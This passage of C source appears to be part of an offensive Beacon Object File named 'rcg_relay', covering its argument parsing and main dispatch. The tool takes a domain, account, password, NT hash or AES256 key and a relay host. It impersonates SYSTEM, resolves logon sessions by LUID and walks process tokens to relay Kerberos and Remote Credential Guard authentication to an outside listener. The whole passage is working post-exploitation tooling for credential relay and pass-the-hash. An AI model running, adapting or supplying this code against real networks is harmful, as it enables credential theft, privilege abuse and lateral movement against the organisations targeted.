        }
    }

    /* Ensure null-terminated working copy */
    if (!local_copy) {
        local_capacity = (size_t)raw_len + 1;
        local_copy = (char *)LocalAlloc_(LMEM_FIXED, local_capacity);
        if (!local_copy) {
            bof_error("[!] Could not allocate argument buffer\n");
            return;
        }
        dg_memcpy(local_copy, raw_args, (size_t)raw_len);
        local_copy[raw_len] = '\0';
        raw_args = local_copy;
    }

    /* Split into tokens */
    char *argv[16] = {0};
    int argc = split_args(raw_args, raw_len, argv, 16);
    if (argc < 0) {
        bof_error("[!] Too many arguments (maximum 16)\n");
        goto done;
    }

    /* Check for enum subcommand */
    if (argc >= 1 && str_ieq(argv[0], "enum")) {
        BOOL verbose = FALSE;
        if (argc > 2) {
            bof_error("[!] enum accepts only [verbose]\n");
            goto done;
        }
        if (argc >= 2) {
            if (str_ieq(argv[1], "verbose"))
                verbose = TRUE;
            else {
                bof_error("[!] enum: unknown option '%s'\n"
                          "    Usage: enum [verbose]\n", argv[1]);
                goto done;
            }
        }
        run_enum(verbose);
        goto done;
    }

    /* Parse keywords vs positionals */
    BOOL all_mode = FALSE;
    BOOL luid_set = FALSE;
    ULONGLONG luid_value = 0;
    RELAY_TARGET relay;
    BOOL relay_set = FALSE;
    int key_type = 0;      /* 0=none, 16=RC4/hash, 32=AES256 */
    char *spn_override = NULL;
    char *pos[8] = {0};
    int npos = 0;

    dg_memset(&relay, 0, sizeof(relay));

    {
        int i;
        for (i = 0; i < argc; i++) {
            if (str_ieq(argv[i], "all")) {
                if (all_mode) {
                    bof_error("[!] Duplicate all option\n");
                    goto done;
                }
                all_mode = TRUE;
                continue;
            }
            if (str_istarts(argv[i], "luid:") && argv[i][5]) {
                if (luid_set) {
                    bof_error("[!] Duplicate luid option\n");
                    goto done;
                }
                if (!parse_hex64(argv[i] + 5, &luid_value)) {
                    bof_error("[!] Invalid luid value: %s\n", argv[i] + 5);
                    goto done;
                }
                luid_set = TRUE;
                continue;
            }
            if (str_istarts(argv[i], "relay:") && argv[i][6]) {
                if (relay_set) {
                    bof_error("[!] Duplicate relay option\n");
                    goto done;
                }
                if (!parse_relay_arg(argv[i] + 6, &relay)) {
                    bof_error("[!] Invalid relay target: %s\n"
                              "    Expected: relay:<host>:<port></path>\n",
                              argv[i] + 6);
                    goto done;
                }
                relay_set = TRUE;
                continue;
            }
            if (str_istarts(argv[i], "hash:") && argv[i][5]) {
                if (key_type) {
                    bof_error("[!] Specify only one key option\n");
                    goto done;
                }
                if (!parse_hex_key(argv[i] + 5, key_bytes, 16)) {
                    bof_error("[!] hash: needs 32 hex chars (NT hash)\n");
                    goto done;
                }
                key_type = 16;
                continue;
            }
            if (str_istarts(argv[i], "aes256:") && argv[i][7]) {
                if (key_type) {
                    bof_error("[!] Specify only one key option\n");
                    goto done;
                }
                if (!parse_hex_key(argv[i] + 7, key_bytes, 32)) {
                    bof_error("[!] aes256: needs 64 hex chars\n");
                    goto done;
                }
                key_type = 32;
                continue;
            }
            if (str_istarts(argv[i], "spn:") && argv[i][4]) {
                if (spn_override) {
                    bof_error("[!] Duplicate spn option\n");
                    goto done;
                }
                spn_override = argv[i] + 4;
                continue;
            }
            if (npos == 8) {
                bof_error("[!] Too many positional arguments\n");
                goto done;
            }
            pos[npos++] = argv[i];
        }
    }

    if (all_mode && luid_set) {
        bof_error("[!] Specify either all or luid:<hex>, not both\n");
        goto done;
    }

    /* Validate relay target is present */
    if (!relay_set) {
        bof_error(
            "[!] rcg_relay: missing relay target or subcommand\n"
            "    Enumerate:  enum [verbose]\n"
            "    Relay:      <domain> <account> <password> "
            "relay:<host>:<port></path> [opts]\n"
            "    Options:    spn:<SPN> luid:<hex> all "
            "hash:<32hex> aes256:<64hex>\n"
            "    Key mode:   <domain> <account> "
            "hash:<32hex> relay:...\n");
        goto done;
    }

    /* Resolve positionals based on key mode */
    char *domain_a = NULL;
    char *account_a = NULL;
    char *password_a = NULL;

    if (key_type) {
        /* Key mode: positionals are <domain> <account> */
        if (npos >= 2) {
            domain_a = pos[0];
            account_a = pos[1];
        }
        password_a = "_"; /* placeholder; raw key overrides the relevant etype */
    } else {
        /* Password mode: <domain> <account> <password> */
        if (npos >= 3) {
            domain_a = pos[0];
            account_a = pos[1];
            password_a = pos[2];
        }
    }

    if (!domain_a || !*domain_a || !account_a || !*account_a ||
        (!key_type && (!password_a || !*password_a))) {
        bof_error(
            "[!] rcg_relay: missing arguments\n"
            "    Enumerate: enum [verbose]\n"
            "    Password:  <domain> <account> <password> "
            "relay:<host>:<port></path> [opts]\n"
            "    NT hash:   <domain> <account> "
            "hash:<32hex> relay:<host>:<port></path> [opts]\n"
            "    AES256:    <domain> <account> "
            "aes256:<64hex> relay:<host>:<port></path> [opts]\n"
            "    Options:   spn:<SPN> luid:<hex> all\n");
        goto done;
    }

    if (npos != (key_type ? 2 : 3)) {
        bof_error("[!] Unexpected positional argument\n");
        goto done;
    }
    if (bof_strlen(domain_a) >= 256 || bof_strlen(account_a) >= 256 ||
        bof_strlen(password_a) >= 256 ||
        (spn_override && bof_strlen(spn_override) >= 256)) {
        bof_error("[!] Domain, account, password, or SPN exceeds 255 characters\n");
        goto done;
    }

    /* Build SPN if not overridden */
    char spn_buf[256];
    const char *handshake_spn;
    if (spn_override) {
        handshake_spn = spn_override;
    } else {
        if (!build_spn_from_account(account_a, domain_a,
                                    spn_buf, sizeof(spn_buf))) {
            bof_error("[!] Generated SPN exceeds 255 characters\n");
            goto done;
        }
        handshake_spn = spn_buf;
    }

    bof_print("[*] rcg_relay: domain=%s account=%s spn=%s\n",
              domain_a, account_a, handshake_spn);
    bof_print("[*] Relay target: %s:%u%s\n",
              relay.host, (unsigned int)relay.port, relay.path);
    if (luid_set) {
        char lid[24];
        fmt_luid(luid_value, lid, sizeof(lid));
        bof_print("[*] Target LUID: %s\n", lid);
    }
    if (all_mode)
        bof_print("[*] Mode: iterate all matching process tokens\n");

    /* Need LUID or all mode */
    if (!luid_set && !all_mode) {
        bof_error("[!] Specify luid:<hex> or all to select which "
                  "session to attempt\n");
        goto done;
    }

    /* State for cleanup path */
    BOF_IMPERSONATION system_impersonation = {0};
    LUID luid;
    SECURITY_LOGON_SESSION_DATA *session = NULL;
    BOOL krb5_init = FALSE, tsssp_init = FALSE;
    BOOL spnego_init = FALSE, gssapi_init = FALSE;

    /* Impersonate SYSTEM */
    if (!bof_impersonate_system(&system_impersonation)) {
        bof_error("[!] SYSTEM impersonation failed\n");
        goto done;
    }
    bof_print("[*] Impersonating SYSTEM\n");

    /* Resolve target SID from LUID */
    if (luid_set) {
        luid.HighPart = (LONG)(luid_value >> 32);
        luid.LowPart = (ULONG)(luid_value & 0xFFFFFFFF);
    } else {
        luid.HighPart = 0;
        luid.LowPart = 0;
    }

    if (luid_set) {
        NTSTATUS status = LsaGetLogonSessionData_(&luid, &session);
        if (status != 0 || !session || !session->Sid) {
            bof_error("[!] Failed to resolve LUID: 0x%08x\n",
                      (unsigned int)status);
            goto cleanup;
        }
    }

    asn1_got_init();
    krb5_init = asn1_startup_krb5();
    if (krb5_init) tsssp_init = asn1_startup_tsssp();
    if (tsssp_init) spnego_init = asn1_startup_spnego();
    if (spnego_init) gssapi_init = asn1_startup_gssapi();
    if (!krb5_init || !tsssp_init || !spnego_init || !gssapi_init) {
        bof_error("[!] ASN.1 initialization failed\n");
        goto cleanup;
    }

    /* Dispatch: iterate process tokens */
    BOOL result;
    if (luid_set) {
        result = iterate_process_tokens(
            session->Sid, TRUE, luid_value,
            domain_a, account_a, password_a, handshake_spn,
            key_type ? key_bytes : NULL, key_type,
            &relay);
    } else {
        /* All mode without a specific LUID uses the same domain-session
         * heuristic. Actual RCG activity is learned only by attempting it. */
        result = iterate_process_tokens(
            NULL, FALSE, 0,
            domain_a, account_a, password_a, handshake_spn,
            key_type ? key_bytes : NULL, key_type,
            &relay);
    }

    if (result)
        bof_print("[*] Relay attempts completed; check listener output\n");

cleanup:
    if (session)
        LsaFreeReturnBuffer_(session);
    if (gssapi_init)  asn1_cleanup_gssapi();
    if (spnego_init)  asn1_cleanup_spnego();
    if (tsssp_init)   asn1_cleanup_tsssp();
    if (krb5_init)    asn1_cleanup_krb5();
    if (!bof_revert(&system_impersonation))
        bof_error("[!] Failed to restore the original thread token\n");

done:
    bof_secure_zero(key_bytes, sizeof(key_bytes));
    if (local_copy) {
        bof_secure_zero(local_copy, local_capacity);
        LocalFree_(local_copy);
    }
}
